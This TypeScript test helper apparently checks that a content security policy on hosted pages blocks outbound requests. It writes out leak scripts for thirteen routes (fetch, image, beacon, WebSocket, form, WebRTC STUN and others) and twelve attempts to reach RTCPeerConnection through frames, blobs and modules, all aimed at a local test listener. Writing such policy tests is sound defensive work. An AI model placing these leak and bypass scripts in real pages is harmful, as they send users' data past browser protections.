import http from 'node:http';
import dgram from 'node:dgram';
import type { AddressInfo } from 'node:net';

/** Every way a page has to reach another server without being asked. */
export const ROUTES = [
  'fetch',
  'image',
  'style',
  'font',
  'frame',
  'worker',
  'beacon',
  'socket',
  'popup',
  'form',
  'navigation',
  'refresh',
  'peer',
] as const;

export type LeakRoute = (typeof ROUTES)[number];

export interface Listener {
  url: string;
  /** Where it listens for peers. A port of its own, as one may be free for TCP and taken for UDP. */
  peer: string;
  /** Names of the routes that got through since the last call. */
  take: () => string[];
  close: () => Promise<void>;
}

/** The script of a page that uses one route. In a real attack the address would carry the data. */
export function leakScript(route: LeakRoute, target: Pick<Listener, 'url' | 'peer'>): string {
  const url = `${target.url}/hit/${route}`;
  const script: Record<LeakRoute, string> = {
    fetch: `fetch('${url}', { mode: 'no-cors' }).catch(() => {});`,
    image: `new Image().src = '${url}';`,
    style: `document.head.append(Object.assign(document.createElement('link'), { rel: 'stylesheet', href: '${url}' }));`,
    font: `document.head.insertAdjacentHTML('beforeend', '<style>@font-face { font-family: x; src: url(${url}) } body { font-family: x }</style>');`,
    frame: `document.body.append(Object.assign(document.createElement('iframe'), { src: '${url}' }));`,
    worker: `new Worker(URL.createObjectURL(new Blob(["fetch('${url}', { mode: 'no-cors' }).catch(() => {})"])));`,
    beacon: `navigator.sendBeacon('${url}', 'leak');`,
    socket: `new WebSocket('${url.replace('http', 'ws')}');`,
    popup: `window.open('${url}');`,
    form: `document.body.insertAdjacentHTML('beforeend', '<form method="post" action="${url}"></form>'); document.forms[0].submit();`,
    navigation: `location.href = '${url}';`,
    refresh: `document.head.insertAdjacentHTML('beforeend', '<meta http-equiv="refresh" content="0;url=${url}">');`,
    peer: `const frame = document.body.appendChild(document.createElement('iframe'));
      for (const { RTCPeerConnection } of [window, frame.contentWindow]) {
        const peer = new RTCPeerConnection({ iceServers: [{ urls: '${target.peer}' }] });
        peer.createDataChannel('leak');
        peer.createOffer().then((offer) => peer.setLocalDescription(offer));
      }`,
  };
  return script[route];
}

const leakBody = (route: LeakRoute, script: string): string =>
  `<!doctype html><html><head><title>${route}</title></head><body><p>${route}</p>${script}</body></html>`;

export const leakPage = (route: LeakRoute, target: Pick<Listener, 'url' | 'peer'>): string =>
  leakBody(route, `<script>${leakScript(route, target)}</script>`);

/** The same as the files of a live page, which may only load its script. */
export const leakFiles = (
  route: LeakRoute,
  target: Pick<Listener, 'url' | 'peer'>,
): Record<string, string> => ({
  'index.html': leakBody(route, '<script src="leak.js"></script>'),
  'leak.js': leakScript(route, target),
});

/** Opens a connection from wherever it runs, if it can, and says so. */
const PEER = `const say = (word) => {
  const out = document.getElementById('out');
  if (out) out.textContent += word + ' '; else parent.postMessage(word, '*');
};
const use = (from) => {
  let Peer;
  try { Peer = from.RTCPeerConnection; } catch {}
  if (!Peer) return say('gone');
  const peer = new Peer({ iceServers: [{ urls: 'STUN' }] });
  peer.createDataChannel('leak');
  peer.createOffer().then((offer) => peer.setLocalDescription(offer));
  say('opened');
};`;

/** Ways in which a live page can look for peer connections. None may find any. */
export const RETURNS: { name: string; script: string }[] = [
  { name: 'names of its own for the window', script: 'function globalThis() {} use(window);' },
  { name: 'strict mode', script: "'use strict'; use(window);" },
  {
    name: 'the prototype of the window',
    script: 'use(Object.getPrototypeOf(window));',
  },
  { name: 'an empty frame', script: 'use(add({}).contentWindow);' },
  {
    name: 'a frame of text with a script inside',
    script: "add({ srcdoc: '<script>' + PEER + 'use(window)</' + 'script>' });",
  },
  {
    name: 'a frame of text that loads a script file',
    script: `add({ srcdoc: '<script src="' + files + 'peer.js"></' + 'script>' });`,
  },
  {
    name: 'a frame of text with a handler',
    script: `add({ srcdoc: '<img src="x:" onerror="parent.postMessage(typeof RTCPeerConnection === \\'function\\' ? \\'opened\\' : \\'gone\\', \\'*\\')">' });`,
  },
  {
    name: 'a frame that loads a page of the artifact',
    script: "add({ src: files + 'other.html' });",
  },
  {
    name: 'a script made from text',
    script: "load({ src: URL.createObjectURL(new Blob([PEER_AGAIN + 'use(window);'])) });",
  },
  {
    name: 'a script written into the page',
    script: "load({ textContent: PEER_AGAIN + 'use(window);' });",
  },
  { name: 'a module', script: "load({ type: 'module', src: files + 'peer.js' });" },
  { name: 'an import', script: "import(files + 'peer.js').catch(() => {});" },
];

/** The files of a page that makes one of these attempts. */
export function returnFiles(
  script: string,
  target: Pick<Listener, 'peer'>,
): Record<string, string> {
  const peer = PEER.replace('STUN', target.peer);
  return {
    'index.html': `<!doctype html><body><output id="out"></output><script src="attempt.js"></script></body>`,
    'other.html': '<!doctype html><script src="peer.js"></script>',
    'peer.js': `{ ${peer} use(window); }`,
    'attempt.js': `${script.startsWith("'use strict'") ? "'use strict';" : ''}
      const files = document.currentScript.src.replace('attempt.js', '');
      const PEER = ${JSON.stringify(peer)}; const PEER_AGAIN = '{' + PEER.replaceAll('const ', 'var ') + '}';
      const make = (name, fields) => Object.assign(document.createElement(name), fields);
      const add = (fields) => document.body.appendChild(make('iframe', fields));
      const load = (fields) => document.head.append(make('script', fields));
      addEventListener('message', ({ data }) => typeof data === 'string' && say(data));
      ${peer.replaceAll('const say', 'var say').replaceAll('const use', 'var use')}
      ${script}
      say('tried');`,
  };
}

/**
 * A live page that makes child frames and tries to use their windows, at once and after they have
 * loaded. It writes down which it could use. The first entry is its own window, which it can.
 */
export const childFiles: Record<string, string> = {
  'index.html': '<!doctype html><body><output></output><script src="children.js"></script></body>',
  'other.html': '<!doctype html><p>Other</p>',
  'children.js': `
    const usable = (get) => {
      try { return Boolean(get()); } catch { return false; }
    };
    const reached = (from) =>
      usable(() => from.document) || usable(() => from.eval) || usable(() => from.RTCPeerConnection);
    const wait = (ms) => new Promise((done) => setTimeout(done, ms));
    const kinds = {
      'no address': {},
      'about:blank': { src: 'about:blank' },
      'srcdoc': { srcdoc: '<p>Text</p>' },
      'srcdoc, asking for the same origin': {
        sandbox: 'allow-scripts allow-same-origin', srcdoc: '<p>Text</p>' },
      'no address, asking for the same origin': { sandbox: 'allow-scripts allow-same-origin' },
      'a page of the artifact': { src: 'other.html' },
    };
    const found = { 'its own': reached(window) };
    const run = async ([name, fields]) => {
      const frame = document.createElement('iframe');
      for (const [key, value] of Object.entries(fields)) frame.setAttribute(key, value);
      const loaded = new Promise((done) => { frame.onload = done; });
      document.body.append(frame);
      const child = frame.contentWindow;
      const look = () => reached(child) || reached(frame.contentWindow) ||
        usable(() => frame.contentDocument) || reached(frames[frames.length - 1]);
      const early = look();
      await Promise.race([loaded, wait(1500)]);
      found[name] = child ? early || look() : 'no window';
    };
    (async () => {
      for (const kind of Object.entries(kinds)) await run(kind);
      document.querySelector('output').textContent = JSON.stringify(found);
    })();`,
};

/** Another server. It also serves the pages without our policy, to show that they do work. */
export async function listen(): Promise<Listener> {
  let hits: string[] = [];
  const server = http.createServer((req, res) => {
    const [, kind, name] = (req.url ?? '').split('/');
    if (kind === 'hit') {
      hits.push(name);
      res.setHeader('Access-Control-Allow-Origin', '*');
      res.end();
      return;
    }
    const route = ROUTES.find((candidate) => candidate === name);
    res.statusCode = kind === 'control' && route ? 200 : 404;
    res.setHeader('Content-Type', 'text/html');
    res.end(res.statusCode === 200 && route ? leakPage(route, { url, peer }) : '');
  });
  server.on('upgrade', (req, socket) => {
    hits.push((req.url ?? '').split('/')[2]);
    socket.destroy();
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const { port } = server.address() as AddressInfo;
  const url = `http://127.0.0.1:${port}`;
  const socket = dgram.createSocket('udp4').on('message', () => hits.push('peer'));
  await new Promise<void>((resolve, reject) => {
    socket.once('error', reject).bind(0, '127.0.0.1', resolve);
  });
  const peer = `stun:127.0.0.1:${socket.address().port}`;
  return {
    url,
    peer,
    take: () => {
      const taken = hits;
      hits = [];
      return taken;
    },
    close: async () => {
      socket.close();
      server.closeAllConnections();
      await new Promise((resolve) => server.close(resolve));
    },
  };
}
